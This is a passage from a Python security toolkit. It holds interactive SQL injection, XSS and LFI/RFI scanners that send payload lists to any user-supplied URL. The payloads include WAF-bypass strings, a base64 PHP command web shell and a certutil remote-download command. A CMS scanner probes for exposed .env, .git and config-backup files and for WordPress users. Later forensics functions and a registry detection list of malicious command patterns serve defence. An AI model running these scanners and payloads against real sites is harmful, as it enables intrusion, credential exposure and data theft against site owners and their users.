            ("Certutil Download", f"certutil -urlcache -split -f http://{ip}:{port}/file.exe C:\\Temp\\file.exe"),
        ]
        for name, cmd in ps_payloads:
            print(f"  {C.CYAN}[{name}]{C.RESET}")
            print(f"  {C.WHITE}{cmd}{C.RESET}\n")


def sqli_tester():
    header("SQL INJECTION TESTER")
    url = input(f"{C.GREEN}[+] URL with parameter (e.g. http://site.com/page?id=1): {C.RESET}").strip()
    if not url:
        return
    if not url.startswith("http"):
        url = "http://" + url
    if "=" not in url:
        print(f"{C.RED}[!] URL must contain a parameter with '=' sign{C.RESET}")
        print(f"{C.YELLOW}    Example: {url}?id=1{C.RESET}")
        print(f"{C.YELLOW}    The '?id=1' part is the parameter to inject into.{C.RESET}")
        return

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    # Parse URL and find parameters
    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query)
    base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    print(f"\n{C.CYAN}[*] Testing SQL injection on {base_url}...{C.RESET}")
    print(f"{C.CYAN}[*] Parameters: {list(params.keys())}{C.RESET}\n")

    payloads = [
        ("Single quote", "'"),
        ("Double quote", '"'),
        ("OR true", "' OR '1'='1"),
        ("OR true (numeric)", " OR 1=1"),
        ("UNION SELECT", "' UNION SELECT NULL--"),
        ("UNION (2 cols)", "' UNION SELECT NULL,NULL--"),
        ("UNION (3 cols)", "' UNION SELECT NULL,NULL,NULL--"),
        ("Comment", "' --"),
        ("Time-based blind", "' OR SLEEP(3)--"),
        ("Time-based blind (MSSQL)", "'; WAITFOR DELAY '0:0:3'--"),
        ("Error-based", "' AND 1=CONVERT(int,@@version)--"),
        ("Stacked queries", "'; SELECT 1--"),
        ("Boolean blind true", "' AND 1=1--"),
        ("Boolean blind false", "' AND 1=2--"),
    ]

    # Get baseline response
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        resp = urllib.request.urlopen(req, timeout=10, context=ctx)
        baseline_body = resp.read().decode(errors="ignore")
        baseline_len = len(baseline_body)
        baseline_code = resp.getcode()
    except Exception as e:
        print(f"{C.RED}[!] Cannot reach baseline URL: {e}{C.RESET}")
        return

    print(f"  {C.DIM}Baseline: HTTP {baseline_code}, {baseline_len} bytes{C.RESET}\n")

    sql_errors = [
        "sql syntax", "mysql", "sqlite", "postgresql", "oracle", "microsoft sql",
        "unterminated", "syntax error", "operand type clash", "quoted string not",
        "you have an error", "warning: mysql", "unclosed quotation",
        "sql command not properly ended", "unexpected end of sql",
    ]

    for param_name in params:
        print(f"{C.BOLD}  Testing parameter: {param_name}{C.RESET}\n")
        original_value = params[param_name][0]

        for idx, (payload_name, payload) in enumerate(payloads, 1):
            print(f"    [{idx}/{len(payloads)}] {payload_name}...", end=" ", flush=True)
            test_params = dict(params)
            test_params[param_name] = [original_value + payload]
            query = urllib.parse.urlencode(test_params, doseq=True)
            test_url = f"{base_url}?{query}"

            try:
                start = time.time()
                req = urllib.request.Request(test_url, headers={"User-Agent": "Mozilla/5.0"})
                resp = urllib.request.urlopen(req, timeout=8, context=ctx)
                elapsed = time.time() - start
                body = resp.read(500_000).decode(errors="ignore")
                code = resp.getcode()

                indicators = []
                for err in sql_errors:
                    if err in body.lower():
                        indicators.append(f"SQL error: '{err}'")

                len_diff = abs(len(body) - baseline_len)
                if len_diff > 500:
                    indicators.append(f"size diff: {len_diff} bytes")

                if elapsed > 2.5 and ("SLEEP" in payload.upper() or "WAITFOR" in payload.upper()):
                    indicators.append(f"time delay: {elapsed:.1f}s")

                if code != baseline_code:
                    indicators.append(f"status changed: {baseline_code} -> {code}")

                if indicators:
                    print(f"{C.RED}[VULN?] {', '.join(indicators)}{C.RESET}")
                else:
                    print(f"{C.DIM}no indicators{C.RESET}")

            except urllib.error.HTTPError as e:
                if e.code == 500:
                    print(f"{C.RED}[VULN?] HTTP 500 (server error){C.RESET}")
                else:
                    print(f"{C.DIM}HTTP {e.code}{C.RESET}")
            except (urllib.error.URLError, socket.timeout, OSError):
                print(f"{C.DIM}timeout{C.RESET}")
            except Exception as e:
                print(f"{C.DIM}error: {e}{C.RESET}")


def xss_scanner():
    header("XSS SCANNER")
    url = input(f"{C.GREEN}[+] URL with parameter (e.g. http://site.com/search?q=test): {C.RESET}").strip()
    if not url:
        return
    if not url.startswith("http"):
        url = "http://" + url
    if "=" not in url:
        print(f"{C.RED}[!] URL must contain a parameter with '=' sign{C.RESET}")
        print(f"{C.YELLOW}    Example: {url}?q=test{C.RESET}")
        print(f"{C.YELLOW}    The '?q=test' part is the parameter to inject into.{C.RESET}")
        return

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query)
    base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    print(f"\n{C.CYAN}[*] Testing XSS on {base_url}...{C.RESET}\n")

    payloads = [
        ("Basic script", "<script>alert(1)</script>"),
        ("IMG onerror", '<img src=x onerror=alert(1)>'),
        ("SVG onload", '<svg onload=alert(1)>'),
        ("Body onload", '<body onload=alert(1)>'),
        ("Event handler", '" onmouseover="alert(1)"'),
        ("Iframe", '<iframe src="javascript:alert(1)">'),
        ("Input autofocus", '<input autofocus onfocus=alert(1)>'),
        ("Anchor", '<a href="javascript:alert(1)">click</a>'),
        ("Double encoding", "%253Cscript%253Ealert(1)%253C/script%253E"),
        ("Template literal", "${alert(1)}"),
        ("Polyglot", "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(1) )//"),
        ("WAF bypass 1", "<ScRiPt>alert(1)</ScRiPt>"),
        ("WAF bypass 2", "<scr<script>ipt>alert(1)</scr</script>ipt>"),
        ("NULL byte", "<scri%00pt>alert(1)</script>"),
    ]

    for param_name in params:
        print(f"{C.BOLD}  Testing parameter: {param_name}{C.RESET}\n")

        for idx, (payload_name, payload) in enumerate(payloads, 1):
            print(f"    [{idx}/{len(payloads)}] {payload_name}...", end=" ", flush=True)
            test_params = dict(params)
            test_params[param_name] = [payload]
            query = urllib.parse.urlencode(test_params, doseq=True)
            test_url = f"{base_url}?{query}"

            try:
                req = urllib.request.Request(test_url, headers={"User-Agent": "Mozilla/5.0"})
                resp = urllib.request.urlopen(req, timeout=8, context=ctx)
                body = resp.read(500_000).decode(errors="ignore")

                if payload in body:
                    print(f"{C.RED}[REFLECTED] payload UNESCAPED in response!{C.RESET}")
                elif payload.replace("<", "&lt;").replace(">", "&gt;") in body:
                    print(f"{C.YELLOW}[ENCODED] HTML-encoded (safe){C.RESET}")
                elif any(p in body.lower() for p in ["alert(1)", "onerror=", "onload=", "javascript:"]):
                    print(f"{C.RED}[PARTIAL] partial reflection{C.RESET}")
                else:
                    print(f"{C.DIM}not reflected{C.RESET}")

            except urllib.error.HTTPError as e:
                if e.code == 403:
                    print(f"{C.GREEN}[BLOCKED] WAF (403){C.RESET}")
                else:
                    print(f"{C.DIM}HTTP {e.code}{C.RESET}")
            except (urllib.error.URLError, socket.timeout, OSError):
                print(f"{C.DIM}timeout{C.RESET}")
            except Exception as e:
                print(f"{C.DIM}error: {e}{C.RESET}")


def lfi_rfi_tester():
    header("LFI / RFI TESTER")
    url = input(f"{C.GREEN}[+] URL with parameter (e.g. http://site.com/page?file=about): {C.RESET}").strip()
    if not url:
        return
    if not url.startswith("http"):
        url = "http://" + url
    if "=" not in url:
        print(f"{C.RED}[!] URL must contain a parameter with '=' sign{C.RESET}")
        print(f"{C.YELLOW}    Example: {url}?file=about{C.RESET}")
        print(f"{C.YELLOW}    The '?file=about' part is the parameter to inject into.{C.RESET}")
        return

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query)
    base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    print(f"\n{C.CYAN}[*] Testing LFI/RFI on {base_url}...{C.RESET}\n")

    lfi_payloads = [
        ("Basic LFI", "/etc/passwd"),
        ("Traversal", "../../../etc/passwd"),
        ("Deep traversal", "../../../../../../etc/passwd"),
        ("Windows", "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"),
        ("Windows (forward)", "../../../../windows/win.ini"),
        ("Null byte", "../../../etc/passwd%00"),
        ("Double encoding", "..%252f..%252f..%252fetc/passwd"),
        ("PHP filter", "php://filter/convert.base64-encode/resource=/etc/passwd"),
        ("PHP input", "php://input"),
        ("Data URI", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4="),
        ("Log poisoning", "/var/log/apache2/access.log"),
        ("Proc self", "/proc/self/environ"),
        ("Windows hosts", "C:\\Windows\\System32\\drivers\\etc\\hosts"),
    ]

    known_signatures = {
        "root:": "Unix /etc/passwd",
        "[fonts]": "Windows win.ini",
        "localhost": "hosts file",
        "HTTP_": "/proc/self/environ",
    }

    for param_name in params:
        print(f"{C.BOLD}  Testing parameter: {param_name}{C.RESET}\n")

        for idx, (payload_name, payload) in enumerate(lfi_payloads, 1):
            print(f"    [{idx}/{len(lfi_payloads)}] {payload_name}...", end=" ", flush=True)
            test_params = dict(params)
            test_params[param_name] = [payload]
            query = urllib.parse.urlencode(test_params, doseq=True)
            test_url = f"{base_url}?{query}"

            try:
                req = urllib.request.Request(test_url, headers={"User-Agent": "Mozilla/5.0"})
                resp = urllib.request.urlopen(req, timeout=8, context=ctx)
                body = resp.read(500_000).decode(errors="ignore")

                found = False
                for sig, desc in known_signatures.items():
                    if sig in body:
                        print(f"{C.RED}[VULN!] {desc} content detected!{C.RESET}")
                        found = True
                        break

                if not found and "base64" in payload:
                    try:
                        decoded = base64.b64decode(body.strip()).decode(errors="ignore")
                        if any(s in decoded for s in known_signatures):
                            print(f"{C.RED}[VULN!] base64 encoded file content!{C.RESET}")
                            found = True
                    except Exception:
                        pass

                if not found:
                    print(f"{C.DIM}no file content{C.RESET}")

            except urllib.error.HTTPError as e:
                print(f"{C.DIM}HTTP {e.code}{C.RESET}")
            except (urllib.error.URLError, socket.timeout, OSError):
                print(f"{C.DIM}timeout{C.RESET}")
            except Exception as e:
                print(f"{C.DIM}error: {e}{C.RESET}")


def cms_scanner():
    header("CMS VULNERABILITY SCANNER")
    target = input(f"{C.GREEN}[+] URL (e.g. https://example.com): {C.RESET}").strip()
    if not target:
        return
    if not target.startswith("http"):
        target = "https://" + target
    target = target.rstrip("/")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    print(f"\n{C.CYAN}[*] Scanning CMS on {target}...{C.RESET}\n")

    def fetch(url):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            resp = urllib.request.urlopen(req, timeout=10, context=ctx)
            return resp.getcode(), resp.read(200000).decode(errors="ignore")
        except urllib.error.HTTPError as e:
            return e.code, ""
        except Exception:
            return 0, ""

    # Detect CMS
    code, body = fetch(target)
    cms = None

    if "wp-content" in body or "wp-includes" in body:
        cms = "WordPress"
    elif "Joomla" in body or "/media/jui/" in body:
        cms = "Joomla"
    elif "Drupal" in body or "drupal.js" in body:
        cms = "Drupal"
    elif "Shopify" in body or "cdn.shopify" in body:
        cms = "Shopify"

    if not cms:
        # Try common CMS files
        for path, cname in [("/wp-login.php", "WordPress"), ("/administrator/", "Joomla"),
                             ("/user/login", "Drupal"), ("/wp-admin/", "WordPress")]:
            c, _ = fetch(target + path)
            if c == 200:
                cms = cname
                break

    if cms:
        print(f"  {C.GREEN}[+] CMS Detected: {C.BOLD}{cms}{C.RESET}\n")
    else:
        print(f"  {C.YELLOW}[-] No common CMS detected. Running generic checks...{C.RESET}\n")

    # WordPress specific
    if cms == "WordPress":
        print(f"{C.BOLD}  [WordPress Checks]{C.RESET}\n")

        # Version
        ver_match = re.search(r'<meta name="generator" content="WordPress ([\d.]+)"', body)
        if ver_match:
            print(f"  {C.RED}[!] WordPress version exposed: {ver_match.group(1)}{C.RESET}")

        wp_paths = [
            ("/wp-json/wp/v2/users", "User enumeration via REST API"),
            ("/wp-json/", "REST API exposed"),
            ("/?author=1", "User enumeration via author"),
            ("/xmlrpc.php", "XML-RPC enabled (brute force vector)"),
            ("/wp-config.php.bak", "Config backup file"),
            ("/wp-config.php~", "Config temp file"),
            ("/wp-content/debug.log", "Debug log exposed"),
            ("/wp-content/uploads/", "Uploads directory listing"),
            ("/readme.html", "WordPress readme (version disclosure)"),
            ("/wp-includes/", "WP includes directory"),
            ("/.wp-config.php.swp", "Vim swap file"),
            ("/wp-cron.php", "WP-Cron enabled"),
        ]

        for path, desc in wp_paths:
            c, b = fetch(target + path)
            if c == 200:
                extra = ""
                if "users" in path and "name" in b:
                    try:
                        users = json.loads(b)
                        names = [u.get("name", u.get("slug", "?")) for u in users[:5]]
                        extra = f" - Users: {', '.join(names)}"
                    except Exception:
                        pass
                print(f"  {C.RED}[FOUND]{C.RESET} {path} - {desc}{extra}")
            else:
                print(f"  {C.DIM}[-] {path}{C.RESET}")

        # Plugin enumeration
        print(f"\n  {C.BOLD}Plugins:{C.RESET}")
        plugins = re.findall(r'/wp-content/plugins/([^/\'"]+)', body)
        for p in sorted(set(plugins)):
            print(f"  {C.WHITE}  - {p}{C.RESET}")

        # Theme
        themes = re.findall(r'/wp-content/themes/([^/\'"]+)', body)
        if themes:
            print(f"\n  {C.BOLD}Theme:{C.RESET} {', '.join(set(themes))}")

    # Generic checks for all sites
    print(f"\n{C.BOLD}  [Generic Checks]{C.RESET}\n")
    generic_paths = [
        ("/.git/config", "Git repository exposed"),
        ("/.env", "Environment file exposed"),
        ("/.htaccess", "Htaccess file readable"),
        ("/robots.txt", "Robots.txt"),
        ("/sitemap.xml", "Sitemap"),
        ("/server-status", "Apache server-status"),
        ("/server-info", "Apache server-info"),
        ("/phpinfo.php", "PHP info page"),
        ("/info.php", "PHP info page"),
        ("/test.php", "Test file"),
        ("/backup/", "Backup directory"),
        ("/admin/", "Admin panel"),
        ("/login/", "Login page"),
        ("/api/", "API endpoint"),
        ("/.DS_Store", "macOS directory file"),
        ("/crossdomain.xml", "Flash cross-domain policy"),
        ("/elmah.axd", ".NET error log"),
        ("/web.config", ".NET config"),
        ("/config.json", "Config file exposed"),
        ("/package.json", "NPM package info"),
    ]

    for path, desc in generic_paths:
        c, b = fetch(target + path)
        if c == 200 and len(b) > 10:
            extra = ""
            if ".git" in path and "[core]" in b:
                extra = " [GIT REPO EXPOSED!]"
            elif ".env" in path and ("=" in b):
                extra = " [SECRETS MAY BE EXPOSED!]"
            print(f"  {C.RED}[FOUND]{C.RESET} {path} - {desc}{extra}")


def vuln_test_server():
    """Start a local intentionally-vulnerable web server for testing SQLi/XSS/LFI scanners."""
    header("VULNERABLE TEST SERVER")
    from http.server import HTTPServer, BaseHTTPRequestHandler

    PORT = 8888
    print(f"{C.CYAN}[*] Starting vulnerable test server on http://localhost:{PORT}{C.RESET}")
    print(f"{C.YELLOW}[!] This server is INTENTIONALLY VULNERABLE — for testing only!{C.RESET}\n")
    print(f"{C.BOLD}  Test URLs:{C.RESET}")
    print(f"  {C.GREEN}SQLi:{C.RESET}  http://localhost:{PORT}/search?id=1")
    print(f"  {C.GREEN}XSS:{C.RESET}   http://localhost:{PORT}/search?q=test")
    print(f"  {C.GREEN}LFI:{C.RESET}   http://localhost:{PORT}/search?file=about")
    print(f"\n{C.DIM}  Press Ctrl+C to stop the server and return to menu.{C.RESET}\n")

    FAKE_DB = {
        "1": {"name": "Admin", "email": "admin@test.com", "role": "administrator"},
        "2": {"name": "User",  "email": "user@test.com",  "role": "member"},
        "3": {"name": "Guest", "email": "guest@test.com", "role": "guest"},
    }

    class VulnHandler(BaseHTTPRequestHandler):
        def log_message(self, fmt, *args):
            print(f"  {C.DIM}[REQ] {args[0]}{C.RESET}")

        def do_GET(self):
            parsed = urllib.parse.urlparse(self.path)
            params = urllib.parse.parse_qs(parsed.query)

            # --- SQLi simulation ---
            if "id" in params:
                user_id = params["id"][0]
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                sql_keywords = ["'", '"', "OR", "UNION", "SELECT", "--", "SLEEP", "WAITFOR",
                                "CONVERT", "1=1", "1=2"]
                is_attack = any(k.lower() in user_id.lower() for k in sql_keywords)
                if is_attack:
                    if "SLEEP" in user_id.upper() or "WAITFOR" in user_id.upper():
                        import time as _t; _t.sleep(3)
                    body = (f"<html><body><h1>Database Error</h1>"
                            f"<p>You have an error in your SQL syntax near '{user_id}' "
                            f"at line 1</p>"
                            f"<p>MySQL server version: 5.7.34</p>"
                            f"<p>Query: SELECT * FROM users WHERE id={user_id}</p>"
                            f"</body></html>")
                else:
                    row = FAKE_DB.get(user_id, None)
                    if row:
                        body = (f"<html><body><h1>User Profile</h1>"
                                f"<p>Name: {row['name']}</p>"
                                f"<p>Email: {row['email']}</p>"
                                f"<p>Role: {row['role']}</p>"
                                f"</body></html>")
                    else:
                        body = "<html><body><h1>User not found</h1></body></html>"
                self.wfile.write(body.encode())
                return

            # --- XSS simulation (reflected) ---
            if "q" in params:
                query = params["q"][0]
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                # Intentionally reflect user input without escaping
                body = (f"<html><body><h1>Search Results</h1>"
                        f"<p>You searched for: {query}</p>"
                        f"<p>No results found for {query}</p>"
                        f"<form><input name='q' value='{query}'></form>"
                        f"</body></html>")
                self.wfile.write(body.encode())
                return

            # --- LFI simulation ---
            if "file" in params:
                filepath = params["file"][0]
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                lfi_indicators = ["..", "/etc/", "\\windows\\", "php://", "data://",
                                  "/proc/", "C:\\", "%2f", "%252f"]
                is_lfi = any(ind.lower() in filepath.lower() for ind in lfi_indicators)
                if is_lfi:
                    if "passwd" in filepath or "etc" in filepath:
                        body = ("root:x:0:0:root:/root:/bin/bash\n"
                                "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
                                "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n")
                    elif "win.ini" in filepath or "windows" in filepath.lower():
                        body = ("[fonts]\n[extensions]\n[mci extensions]\n"
                                "[Mail]\nMAPI=1\n")
                    elif "hosts" in filepath:
                        body = ("127.0.0.1  localhost\n::1  localhost\n")
                    elif "environ" in filepath or "proc" in filepath:
                        body = ("HTTP_HOST=localhost\nHTTP_USER_AGENT=Mozilla\n"
                                "SERVER_SOFTWARE=Apache/2.4\nDOCUMENT_ROOT=/var/www/html\n")
                    elif "php://" in filepath or "base64" in filepath:
                        body = base64.b64encode(b"root:x:0:0:root:/root:/bin/bash\n").decode()
                    else:
                        body = f"<html><body>Included: {filepath}</body></html>"
                else:
                    pages = {"about": "About us page content.", "home": "Welcome!",
                             "contact": "Contact us at test@test.com"}
                    body = (f"<html><body><h1>{filepath}</h1>"
                            f"<p>{pages.get(filepath, 'Page not found')}</p>"
                            f"</body></html>")
                self.wfile.write(body.encode())
                return

            # Default page
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            body = (f"<html><body><h1>Vulnerable Test App</h1>"
                    f"<p><a href='/search?id=1'>SQLi Test (?id=1)</a></p>"
                    f"<p><a href='/search?q=hello'>XSS Test (?q=hello)</a></p>"
                    f"<p><a href='/search?file=about'>LFI Test (?file=about)</a></p>"
                    f"</body></html>")
            self.wfile.write(body.encode())

    try:
        server = HTTPServer(("127.0.0.1", PORT), VulnHandler)
        server.serve_forever()
    except KeyboardInterrupt:
        server.server_close()
        print(f"\n{C.CYAN}[*] Server stopped.{C.RESET}")
    except OSError as e:
        print(f"{C.RED}[!] Cannot start server: {e}{C.RESET}")
        print(f"{C.YELLOW}    Port {PORT} may be in use. Close other programs or try again.{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  NEW: FORENSICS & ANALYSIS TAB
# ═══════════════════════════════════════════════════════════════════

def file_analyzer():
    header("FILE ANALYZER")
    path = input(f"{C.GREEN}[+] File path: {C.RESET}").strip().strip('"')
    if not path or not os.path.isfile(path):
        print(f"{C.RED}[!] File not found{C.RESET}")
        return

    size = os.path.getsize(path)
    print(f"\n{C.BOLD}[1] Basic Info:{C.RESET}")
    print(f"  Name: {os.path.basename(path)}")
    print(f"  Size: {size} bytes ({size/1024:.1f} KB)")
    print(f"  Path: {os.path.abspath(path)}")

    # Timestamps
    import stat
    st = os.stat(path)
    print(f"  Created:  {datetime.fromtimestamp(st.st_ctime)}")
    print(f"  Modified: {datetime.fromtimestamp(st.st_mtime)}")
    print(f"  Accessed: {datetime.fromtimestamp(st.st_atime)}")

    # Read file once (cap at 100MB for analysis)
    max_read = 100 * 1024 * 1024
    with open(path, "rb") as f:
        data = f.read(max_read)
    header_bytes = data[:32]

    # Magic bytes
    print(f"\n{C.BOLD}[2] Magic Bytes / File Type:{C.RESET}")
    hex_header = header_bytes[:16].hex()
    print(f"  Hex: {hex_header}")

    magic_sigs = {
        b'\x89PNG': "PNG Image",
        b'\xff\xd8\xff': "JPEG Image",
        b'GIF87a': "GIF Image (87a)",
        b'GIF89a': "GIF Image (89a)",
        b'BM': "BMP Image",
        b'PK\x03\x04': "ZIP Archive / Office Document",
        b'PK\x05\x06': "ZIP Archive (empty)",
        b'\x1f\x8b': "GZIP Archive",
        b'Rar!\x1a\x07': "RAR Archive",
        b'7z\xbc\xaf': "7-Zip Archive",
        b'\x25PDF': "PDF Document",
        b'MZ': "Windows Executable (PE)",
        b'\x7fELF': "Linux Executable (ELF)",
        b'\xfe\xed\xfa': "macOS Mach-O",
        b'\xca\xfe\xba\xbe': "Java Class / macOS Fat Binary",
        b'SQLite': "SQLite Database",
        b'\xd0\xcf\x11\xe0': "MS Office Legacy (doc/xls/ppt)",
        b'RIFF': "RIFF (AVI/WAV)",
        b'\x00\x00\x01\x00': "ICO Icon",
        b'ID3': "MP3 Audio (ID3)",
        b'\xff\xfb': "MP3 Audio",
        b'OggS': "OGG Audio/Video",
        b'\x1a\x45\xdf\xa3': "MKV/WebM Video",
        b'\x00\x00\x00\x1c\x66\x74\x79\x70': "MP4 Video",
    }

    detected_type = "Unknown"
    for sig, ftype in magic_sigs.items():
        if header_bytes[:len(sig)] == sig:
            detected_type = ftype
            break
    print(f"  Type: {C.CYAN}{detected_type}{C.RESET}")

    # PE analysis for executables
    if header_bytes[:2] == b'MZ':
        print(f"\n{C.BOLD}[3] PE Analysis:{C.RESET}")
        try:
            pe_offset = struct.unpack_from("<I", data, 0x3C)[0]
            if data[pe_offset:pe_offset+4] == b"PE\x00\x00":
                machine = struct.unpack_from("<H", data, pe_offset + 4)[0]
                machines = {0x14c: "x86 (32-bit)", 0x8664: "x64 (64-bit)", 0xaa64: "ARM64"}
                print(f"  Architecture: {machines.get(machine, f'Unknown ({hex(machine)})')}")
                timestamp = struct.unpack_from("<I", data, pe_offset + 8)[0]
                try:
                    print(f"  Compile time: {datetime.fromtimestamp(timestamp)}")
                except (OSError, ValueError, OverflowError):
                    print(f"  Compile time: {timestamp} (raw, out of range)")
                # Check for common sections
                num_sections = struct.unpack_from("<H", data, pe_offset + 6)[0]
                print(f"  Sections: {num_sections}")
        except Exception:
            pass

        # Strings analysis
        print(f"\n{C.BOLD}[4] Interesting Strings:{C.RESET}")
        strings_found = re.findall(rb'[\x20-\x7e]{8,}', data)
        suspicious_strings = []
        interesting_patterns = [
            r'http[s]?://', r'\\\\', r'cmd\.exe', r'powershell', r'reg\s+add',
            r'password', r'admin', r'hack', r'exploit', r'shell', r'inject',
            r'download', r'upload', r'socket', r'connect', r'HKEY_',
        ]
        for s in strings_found:
            s_decoded = s.decode(errors="ignore")
            for pat in interesting_patterns:
                if re.search(pat, s_decoded, re.I):
                    suspicious_strings.append(s_decoded[:100])
                    break
        for s in suspicious_strings[:20]:
            print(f"  {C.YELLOW}{s}{C.RESET}")
    else:
        # Entropy for non-PE
        print(f"\n{C.BOLD}[3] Entropy Analysis:{C.RESET}")
        freq = [0] * 256
        for b in data:
            freq[b] += 1
        entropy = -sum((f/len(data)) * math.log2(f/len(data)) for f in freq if f > 0) if data else 0
        print(f"  Entropy: {entropy:.4f} bits/byte")
        if entropy > 7.5:
            print(f"  {C.YELLOW}[!] High entropy - likely encrypted or compressed{C.RESET}")
        elif entropy < 1.0:
            print(f"  {C.YELLOW}[!] Very low entropy - mostly empty/uniform data{C.RESET}")
        else:
            print(f"  {C.GREEN}[+] Normal entropy range{C.RESET}")

    # Hashes (use incremental if file > 100MB)
    print(f"\n{C.BOLD}[{'4' if header_bytes[:2] != b'MZ' else '5'}] File Hashes:{C.RESET}")
    if size <= max_read:
        print(f"  MD5:    {hashlib.md5(data).hexdigest()}")
        print(f"  SHA1:   {hashlib.sha1(data).hexdigest()}")
        print(f"  SHA256: {hashlib.sha256(data).hexdigest()}")
    else:
        md5, sha1, sha256 = hashlib.md5(), hashlib.sha1(), hashlib.sha256()
        with open(path, "rb") as hf:
            while True:
                chunk = hf.read(65536)
                if not chunk:
                    break
                md5.update(chunk); sha1.update(chunk); sha256.update(chunk)
        print(f"  MD5:    {md5.hexdigest()}")
        print(f"  SHA1:   {sha1.hexdigest()}")
        print(f"  SHA256: {sha256.hexdigest()}")


def malware_hash_check():
    header("MALWARE HASH CHECKER")
    print(f"  {C.YELLOW}[1]{C.RESET} Check file by path")
    print(f"  {C.YELLOW}[2]{C.RESET} Check hash directly")

    choice = input(f"\n{C.GREEN}[?] Choice: {C.RESET}").strip()

    if choice == "1":
        path = input(f"{C.GREEN}[+] File path: {C.RESET}").strip().strip('"')
        if not os.path.isfile(path):
            print(f"{C.RED}[!] File not found{C.RESET}")
            return
        _md5, _sha1, _sha256 = hashlib.md5(), hashlib.sha1(), hashlib.sha256()
        with open(path, "rb") as f:
            while True:
                chunk = f.read(65536)
                if not chunk:
                    break
                _md5.update(chunk); _sha1.update(chunk); _sha256.update(chunk)
        sha256 = _sha256.hexdigest()
        md5 = _md5.hexdigest()
        sha1 = _sha1.hexdigest()
        print(f"\n  {C.WHITE}File: {os.path.basename(path)}{C.RESET}")
    elif choice == "2":
        sha256 = input(f"{C.GREEN}[+] SHA256 hash: {C.RESET}").strip()
        md5 = input(f"{C.GREEN}[+] MD5 hash (optional): {C.RESET}").strip() or "N/A"
        sha1 = "N/A"
    else:
        return

    print(f"  MD5:    {md5}")
    print(f"  SHA1:   {sha1}")
    print(f"  SHA256: {sha256}")

    # Check against known malware hashes (offline patterns)
    print(f"\n{C.BOLD}[*] Analysis:{C.RESET}")

    # Known test file hashes
    known_malware = {
        "44d88612fea8a8f36de82e1278abb02f": "EICAR Test File",
        "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f": "EICAR Test File (SHA256)",
    }

    if md5 in known_malware:
        print(f"  {C.RED}[!!!] KNOWN MALWARE: {known_malware[md5]}{C.RESET}")
    elif sha256 in known_malware:
        print(f"  {C.RED}[!!!] KNOWN MALWARE: {known_malware[sha256]}{C.RESET}")
    else:
        print(f"  {C.GREEN}[+] Not in local known-malware database{C.RESET}")

    # PE checks if file
    if choice == "1":
        with open(path, "rb") as f:
            header_bytes = f.read(2)
        if header_bytes == b"MZ":
            print(f"  {C.YELLOW}[*] Windows executable detected{C.RESET}")
            # Check if signed
            try:
                result = _run(
                    ["powershell", "-Command", f"(Get-AuthenticodeSignature '{path}').Status"],
                    capture_output=True, text=True, timeout=15
                )
                sig_status = result.stdout.strip()
                if sig_status == "Valid":
                    print(f"  {C.GREEN}[+] Digital signature: VALID{C.RESET}")
                elif sig_status == "NotSigned":
                    print(f"  {C.YELLOW}[!] Digital signature: NOT SIGNED{C.RESET}")
                else:
                    print(f"  {C.RED}[!] Digital signature: {sig_status}{C.RESET}")
            except Exception:
                pass

    print(f"\n{C.BOLD}[*] Check online (copy hash):{C.RESET}")
    print(f"  {C.CYAN}https://www.virustotal.com/gui/search/{sha256}{C.RESET}")
    print(f"  {C.CYAN}https://www.hybrid-analysis.com/search?query={sha256}{C.RESET}")
    print(f"  {C.CYAN}https://bazaar.abuse.ch/browse.php?search=sha256:{sha256}{C.RESET}")


def registry_analyzer():
    header("REGISTRY ANALYZER")
    print(f"{C.CYAN}[*] Analyzing Windows Registry for persistence & suspicious entries...{C.RESET}\n")

    if os.name != "nt":
        print(f"{C.RED}[!] Windows only{C.RESET}")
        return

    suspicious_total = []

    # Known safe autorun programs (lowercase exe names)
    known_safe = {
        "securityhealthsystray.exe", "onedrive.exe", "discord.exe", "steam.exe",
        "spotify.exe", "teams.exe", "msedge.exe", "chrome.exe", "firefox.exe",
        "itunes.exe", "googledrivesync.exe", "dropbox.exe", "slack.exe",
        "realtekservice", "rtkaudservice", "rtkauduservice", "nvcontainer.exe",
        "nvcplui.exe", "igfxtray.exe", "itype.exe", "ipoint.exe",
        "smartpss", "medal.exe", "signal.exe", "telegram.exe", "brave.exe",
    }

    # Suspicious indicators in registry values
    sus_indicators = [
        "\\temp\\", "\\tmp\\", "\\appdata\\local\\temp", "\\downloads\\",
        "powershell -e", "powershell -enc", "powershell -nop", "powershell -w hidden",
        "cmd.exe /c", "cmd /c", "cmd.exe /k",
        "mshta", "wscript", "cscript", "regsvr32 /s", "certutil -urlcache",
        "bitsadmin /transfer", "rundll32 javascript", "schtasks /create",
        "http://", "https://", "ftp://",
        ".vbs", ".hta", ".js\"", ".ps1\"", ".bat\"",
        "bypass", "-noprofile", "-windowstyle hidden",
    ]

    def classify_entry(name, value):
        """Returns: 'safe', 'suspicious', or 'unknown'"""
        val_lower = value.lower()
        name_lower = name.lower()
        # Check if known safe
        for safe in known_safe:
